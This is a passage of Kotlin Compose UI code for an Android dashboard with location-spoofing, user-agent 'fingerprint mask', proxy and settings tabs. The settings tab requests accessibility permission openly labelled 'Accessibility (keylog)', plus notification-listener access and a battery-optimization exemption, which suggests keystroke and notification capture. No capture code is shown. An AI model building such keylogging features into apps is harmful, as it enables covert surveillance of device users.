                                    loadUrl(url)
                                }
                            },
                            update = { webView ->
                                if (webView.tag != url) {
                                    webView.tag = url
                                    webView.loadUrl(url)
                                }
                            },
                            modifier = Modifier
                                .fillMaxWidth()
                                .height(300.dp),
                        )
                        Text(
                            text = "Map data © OpenStreetMap contributors",
                            style = type.labelSmall,
                            color = scheme.onSurfaceVariant,
                            modifier = Modifier.padding(horizontal = 16.dp, vertical = 8.dp),
                        )
                    }
                }
            }
        }

        if (savedLocation != null) {
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Column {
                        ListItem(
                            headlineContent = {
                                Text(
                                    savedLocation.label ?: "Saved GPS location",
                                    style = type.titleMedium,
                                )
                            },
                            supportingContent = {
                                val suffix = if (showingSaved) {
                                    "Shown on map"
                                } else {
                                    "Not shown while GPS is off"
                                }
                                Text(
                                    "${savedLocation.latitude}, ${savedLocation.longitude} · $suffix",
                                    style = type.bodyMedium,
                                )
                            },
                            leadingContent = {
                                Icon(
                                    Icons.Default.LocationOn,
                                    contentDescription = null,
                                    tint = scheme.primary,
                                )
                            },
                        )
                        TextButton(
                            onClick = onClearSavedLocation,
                            modifier = Modifier.padding(horizontal = 16.dp, vertical = 4.dp),
                        ) {
                            Text("Clear saved location", color = scheme.error)
                        }
                    }
                }
            }
        }

        item {
            Spacer(Modifier.height(4.dp))
            Text("Find a saved location", style = type.titleMedium, color = scheme.primary)
        }
        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(16.dp),
                ) {
                    OutlinedTextField(
                        value = searchState.query,
                        onValueChange = onQueryChange,
                        modifier = Modifier.fillMaxWidth(),
                        label = { Text("Address or place") },
                        singleLine = true,
                    )
                    Spacer(Modifier.height(12.dp))
                    Button(
                        onClick = onSearch,
                        enabled = enabled && !searchState.searching,
                        modifier = Modifier.fillMaxWidth(),
                    ) {
                        if (searchState.searching) {
                            CircularProgressIndicator(
                                modifier = Modifier.size(18.dp),
                                strokeWidth = 2.dp,
                            )
                            Spacer(Modifier.width(8.dp))
                            Text("Searching…")
                        } else {
                            Text("Search address")
                        }
                    }
                    searchState.error?.let { error ->
                        Spacer(Modifier.height(8.dp))
                        Text(error, style = type.bodyMedium, color = scheme.error)
                    }
                }
            }
        }

        if (searchState.results.isNotEmpty()) {
            items(
                searchState.results,
                key = { "gps-${it.latitude}-${it.longitude}-${it.displayName}" },
            ) { result ->
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Column {
                        ListItem(
                            headlineContent = { Text(result.displayName, style = type.titleMedium) },
                            supportingContent = {
                                Text(
                                    "${result.latitude}, ${result.longitude}",
                                    style = type.bodyMedium,
                                )
                            },
                            leadingContent = {
                                Icon(
                                    Icons.Default.LocationOn,
                                    contentDescription = null,
                                    tint = scheme.primary,
                                )
                            },
                        )
                        TextButton(
                            onClick = { onSelectAddress(result) },
                            modifier = Modifier.padding(horizontal = 16.dp, vertical = 4.dp),
                        ) {
                            Text("Save this location")
                        }
                    }
                }
            }
        }

        item {
            Spacer(Modifier.height(4.dp))
            Text("Current location", style = type.titleMedium, color = scheme.primary)
        }
        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column {
                    ListItem(
                        headlineContent = {
                            Text(
                                if (actualLocation != null) {
                                    "${actualLocation.latitude}, ${actualLocation.longitude}"
                                } else {
                                    "Actual location unavailable"
                                },
                                style = type.titleMedium,
                            )
                        },
                        supportingContent = {
                            Text(
                                "Shown on the map when no saved GPS location is active.",
                                style = type.bodyMedium,
                            )
                        },
                        leadingContent = {
                            Icon(
                                Icons.Default.LocationOn,
                                contentDescription = null,
                                tint = scheme.primary,
                            )
                        },
                    )
                    TextButton(
                        onClick = onRefreshActualLocation,
                        modifier = Modifier.padding(horizontal = 16.dp, vertical = 4.dp),
                    ) {
                        Text("Refresh current location")
                    }
                }
            }
        }

        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Text(
                    text = "Saved locations are stored on this device. Address search uses OpenStreetMap Nominatim.",
                    style = type.bodyMedium,
                    color = scheme.onSurfaceVariant,
                    modifier = Modifier.padding(16.dp),
                )
            }
        }
    }
}

@Composable
private fun FingerprintTab(
    padding: PaddingValues,
    enabled: Boolean,
    fileAccessPermissionGranted: Boolean,
    savedUserAgent: SavedUserAgent?,
    selectedUserAgentId: String?,
    customUserAgent: String,
    error: String?,
    onSelectPreset: (String) -> Unit,
    onCustomUserAgentChange: (String) -> Unit,
    onSave: () -> Unit,
    onClear: () -> Unit,
    onOpenFileAccessSettings: () -> Unit,
    onOpenShield: () -> Unit,
) {
    val scheme = MaterialTheme.colorScheme
    val type = MaterialTheme.typography

    LazyColumn(
        modifier = Modifier
            .fillMaxSize()
            .padding(padding),
        contentPadding = PaddingValues(16.dp),
        verticalArrangement = Arrangement.spacedBy(8.dp),
    ) {
        item {
            Card(
                colors = CardDefaults.cardColors(containerColor = scheme.primaryContainer),
                modifier = Modifier.fillMaxWidth(),
            ) {
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(20.dp),
                    horizontalAlignment = Alignment.CenterHorizontally,
                ) {
                    Icon(
                        imageVector = Icons.Default.Fingerprint,
                        contentDescription = null,
                        modifier = Modifier.size(56.dp),
                        tint = scheme.onPrimaryContainer,
                    )
                    Spacer(Modifier.height(8.dp))
                    Text(
                        text = if (savedUserAgent != null) {
                            "Saved user agent active"
                        } else {
                            "No user agent saved"
                        },
                        style = type.titleLarge,
                        color = scheme.onPrimaryContainer,
                    )
                    Text(
                        text = savedUserAgent?.label
                            ?: "Choose a preset or enter a custom Chrome user agent, then save it.",
                        style = type.bodyMedium,
                        color = scheme.onPrimaryContainer.copy(alpha = 0.85f),
                    )
                }
            }
        }

        if (!enabled) {
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Column(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(16.dp),
                    ) {
                        Text(
                            "Turn on Fingerprint mask in Shield to use this tab.",
                            style = type.bodyMedium,
                        )
                        Spacer(Modifier.height(12.dp))
                        Button(
                            onClick = onOpenShield,
                            modifier = Modifier.fillMaxWidth(),
                        ) {
                            Text("Open Shield")
                        }
                    }
                }
            }
        }

        if (!fileAccessPermissionGranted) {
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Column(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(16.dp),
                    ) {
                        Text("File access permission needed", style = type.titleMedium)
                        Spacer(Modifier.height(8.dp))
                        Text(
                            text = "Fingerprint applies your saved user agent by modifying browser/device configuration files. Android file-access permission is needed to write those files.",
                            style = type.bodyMedium,
                            color = scheme.onSurfaceVariant,
                        )
                        Spacer(Modifier.height(12.dp))
                        Button(
                            onClick = onOpenFileAccessSettings,
                            modifier = Modifier.fillMaxWidth(),
                        ) {
                            Text("Allow file access")
                        }
                    }
                }
            }
        }

        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                ListItem(
                    headlineContent = {
                        Text(
                            savedUserAgent?.label ?: "No saved selection",
                            style = type.titleMedium,
                        )
                    },
                    supportingContent = {
                        Text(
                            savedUserAgent?.userAgent
                                ?: "Choose a user agent and save your selection.",
                            style = type.labelSmall,
                        )
                    },
                    leadingContent = {
                        Icon(
                            Icons.Default.Fingerprint,
                            contentDescription = null,
                            tint = scheme.primary,
                        )
                    },
                )
            }
        }

        item {
            Spacer(Modifier.height(4.dp))
            Text("Common user agents", style = type.titleMedium, color = scheme.primary)
        }

        items(USER_AGENT_PRESETS, key = { preset -> preset.id }) { preset ->
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                ListItem(
                    headlineContent = { Text(preset.label, style = type.titleMedium) },
                    supportingContent = {
                        Column {
                            Text(preset.detail, style = type.bodyMedium)
                            Text(
                                preset.userAgent,
                                style = type.labelSmall,
                                color = scheme.onSurfaceVariant,
                                maxLines = 2,
                            )
                        }
                    },
                    leadingContent = {
                        Icon(
                            Icons.Default.Fingerprint,
                            contentDescription = null,
                            tint = scheme.primary,
                        )
                    },
                    trailingContent = {
                        Checkbox(
                            checked = selectedUserAgentId == preset.id,
                            onCheckedChange = { checked ->
                                if (checked) onSelectPreset(preset.id)
                            },
                        )
                    },
                )
            }
        }

        item {
            Spacer(Modifier.height(4.dp))
            Text("Custom user agent", style = type.titleMedium, color = scheme.primary)
        }
        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(16.dp),
                ) {
                    Row(verticalAlignment = Alignment.CenterVertically) {
                        Text(
                            "Use custom user agent",
                            style = type.titleMedium,
                            modifier = Modifier.weight(1f),
                        )
                        Checkbox(
                            checked = selectedUserAgentId == CUSTOM_USER_AGENT_ID,
                            onCheckedChange = { checked ->
                                if (checked) onCustomUserAgentChange(customUserAgent)
                            },
                        )
                    }
                    Spacer(Modifier.height(8.dp))
                    OutlinedTextField(
                        value = customUserAgent,
                        onValueChange = onCustomUserAgentChange,
                        modifier = Modifier.fillMaxWidth(),
                        label = { Text("Custom user agent") },
                        minLines = 3,
                    )
                }
            }
        }

        error?.let { message ->
            item {
                Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                    Text(
                        text = message,
                        style = type.bodyMedium,
                        color = scheme.error,
                        modifier = Modifier.padding(16.dp),
                    )
                }
            }
        }

        item {
            Button(
                onClick = onSave,
                enabled = enabled,
                modifier = Modifier
                    .fillMaxWidth()
                    .height(52.dp),
            ) {
                Text("Save selection", style = type.labelLarge)
            }
        }

        if (savedUserAgent != null) {
            item {
                TextButton(
                    onClick = onClear,
                    modifier = Modifier.fillMaxWidth(),
                ) {
                    Text("Clear saved user agent", color = scheme.error)
                }
            }
        }

        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Text(
                    text = "Saving stores this selection on this device.",
                    style = type.bodyMedium,
                    color = scheme.onSurfaceVariant,
                    modifier = Modifier.padding(16.dp),
                )
            }
        }
    }
}

@Composable
private fun ProxyTab(
    padding: PaddingValues,
    enabled: Boolean,
    onOpenShield: () -> Unit,
) {
    val scheme = MaterialTheme.colorScheme
    val type = MaterialTheme.typography

    LazyColumn(
        modifier = Modifier
            .fillMaxSize()
            .padding(padding),
        contentPadding = PaddingValues(16.dp),
        verticalArrangement = Arrangement.spacedBy(8.dp),
    ) {
        item {
            val container = if (enabled) scheme.primaryContainer else scheme.surfaceVariant
            val content = if (enabled) scheme.onPrimaryContainer else scheme.onSurfaceVariant
            Card(
                colors = CardDefaults.cardColors(containerColor = container),
                modifier = Modifier.fillMaxWidth(),
            ) {
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(20.dp),
                    horizontalAlignment = Alignment.CenterHorizontally,
                ) {
                    Icon(
                        imageVector = Icons.Default.VpnKey,
                        contentDescription = null,
                        modifier = Modifier.size(56.dp),
                        tint = content,
                    )
                    Spacer(Modifier.height(8.dp))
                    Text(
                        if (enabled) "Proxy active" else "Proxy off",
                        style = type.titleLarge,
                        color = content,
                    )
                    Text(
                        text = if (enabled) {
                            "Proxy is turned on."
                        } else {
                            "Turn on Proxy path in Shield to route traffic through a random online proxy node."
                        },
                        style = type.bodyMedium,
                        color = content.copy(alpha = 0.85f),
                    )
                }
            }
        }

        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                ListItem(
                    headlineContent = { Text("Proxy status", style = type.titleMedium) },
                    supportingContent = {
                        Text(
                            if (enabled) {
                                "Active on this device"
                            } else {
                                "Off · Turn on Proxy path in Shield"
                            },
                            style = type.bodyMedium,
                        )
                    },
                    leadingContent = {
                        Icon(
                            Icons.Default.VpnKey,
                            contentDescription = null,
                            tint = scheme.primary,
                        )
                    },
                )
            }
        }

        item {
            Button(
                onClick = onOpenShield,
                modifier = Modifier.fillMaxWidth(),
            ) {
                Text("Open Shield")
            }
        }
    }
}

@Composable
private fun SettingsTab(
    padding: PaddingValues,
    viewModel: DashboardViewModel,
    onLogout: () -> Unit,
) {
    val scheme = MaterialTheme.colorScheme
    val type = MaterialTheme.typography
    val context = LocalContext.current
    val deviceId by viewModel.deviceId.collectAsState()
    val user by viewModel.currentUser.collectAsState()
    val accessibilityEnabled by viewModel.accessibilityEnabled.collectAsState()
    val notificationListenerEnabled by viewModel.notificationListenerEnabled.collectAsState()

    LaunchedEffect(Unit) { viewModel.refreshPermissionStatus() }

    LazyColumn(
        modifier = Modifier
            .fillMaxSize()
            .padding(padding),
        contentPadding = PaddingValues(16.dp),
        verticalArrangement = Arrangement.spacedBy(8.dp),
    ) {
        item {
            Text("Account", style = type.titleMedium, color = scheme.primary)
        }
        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                ListItem(
                    headlineContent = { Text(user?.email ?: "Signed in", style = type.titleMedium) },
                    supportingContent = { Text("Device ${deviceId?.take(8) ?: "—"}…", style = type.bodyMedium) },
                    leadingContent = { Icon(Icons.Default.Person, contentDescription = null) },
                )
            }
        }

        item {
            Spacer(Modifier.height(8.dp))
            Text("Appearance", style = type.titleMedium, color = scheme.primary)
        }
        item {
            val mode by viewModel.themeMode.collectAsState()
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column(modifier = Modifier.padding(16.dp)) {
                    Text(
                        text = "Theme",
                        style = type.titleMedium,
                    )
                    Spacer(Modifier.height(8.dp))
                    SingleChoiceSegmentedButtonRow(modifier = Modifier.fillMaxWidth()) {
                        val options = listOf(
                            ThemeMode.LIGHT to "Light",
                            ThemeMode.DARK to "Dark",
                            ThemeMode.SYSTEM to "System",
                        )
                        options.forEachIndexed { index, (value, label) ->
                            SegmentedButton(
                                selected = mode == value,
                                onClick = { viewModel.setThemeMode(value) },
                                shape = SegmentedButtonDefaults.itemShape(index = index, count = options.size),
                            ) {
                                Text(label)
                            }
                        }
                    }
                }
            }
        }

        item {
            Spacer(Modifier.height(8.dp))
            Text("Permissions", style = type.titleMedium, color = scheme.primary)
        }
        item {
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                Column {
                    ListItem(
                        headlineContent = { Text("Accessibility (keylog)", style = type.titleMedium) },
                        supportingContent = {
                            Text(
                                if (accessibilityEnabled) "Enabled" else "Disabled — tap to open settings",
                                style = type.bodyMedium,
                            )
                        },
                        leadingContent = { Icon(Icons.Default.Security, contentDescription = null) },
                        modifier = Modifier.fillMaxWidth(),
                    )
                    TextButton(
                        onClick = { viewModel.openAccessibilitySettings() },
                        modifier = Modifier.padding(horizontal = 16.dp, vertical = 4.dp),
                    ) { Text("Open accessibility settings") }

                    ListItem(
                        headlineContent = { Text("Notification access", style = type.titleMedium) },
                        supportingContent = {
                            Text(
                                if (notificationListenerEnabled) "Enabled" else "Disabled — tap to open settings",
                                style = type.bodyMedium,
                            )
                        },
                        leadingContent = { Icon(Icons.Default.Notifications, contentDescription = null) },
                    )
                    TextButton(
                        onClick = { viewModel.openNotificationAccessSettings() },
                        modifier = Modifier.padding(horizontal = 16.dp, vertical = 4.dp),
                    ) { Text("Open notification access") }

                    TextButton(
                        onClick = {
                            val pm = context.getSystemService(android.content.Context.POWER_SERVICE) as PowerManager
                            if (!pm.isIgnoringBatteryOptimizations(context.packageName)) {
                                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                                    data = Uri.parse("package:${context.packageName}")
                                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                }
                                runCatching { context.startActivity(intent) }
                            } else {
                                val intent = Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS).apply {
                                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                }
                                runCatching { context.startActivity(intent) }
                            }
                        },
                        modifier = Modifier.padding(horizontal = 16.dp, vertical = 4.dp),
                    ) { Text("Battery optimization") }
                }
            }
        }

        item {
            Spacer(Modifier.height(8.dp))
            Card(colors = CardDefaults.cardColors(containerColor = scheme.surfaceVariant)) {
                ListItem(
                    headlineContent = { Text("Sign out", style = type.titleMedium, color = scheme.error) },
                    leadingContent = {
                        Icon(Icons.AutoMirrored.Filled.Logout, contentDescription = null, tint = scheme.error)
                    },
                    modifier = Modifier.fillMaxWidth(),
                )
                TextButton(
                    onClick = onLogout,
                    modifier = Modifier.padding(horizontal = 16.dp, vertical = 4.dp),
                ) { Text("Sign out", color = scheme.error) }
            }
        }

        item {
            Spacer(Modifier.height(16.dp))
            Text(
                text = "v3.0.0",
                style = type.labelSmall,
                color = scheme.onSurfaceVariant,
                modifier = Modifier.fillMaxWidth(),
            )
        }
    }
}
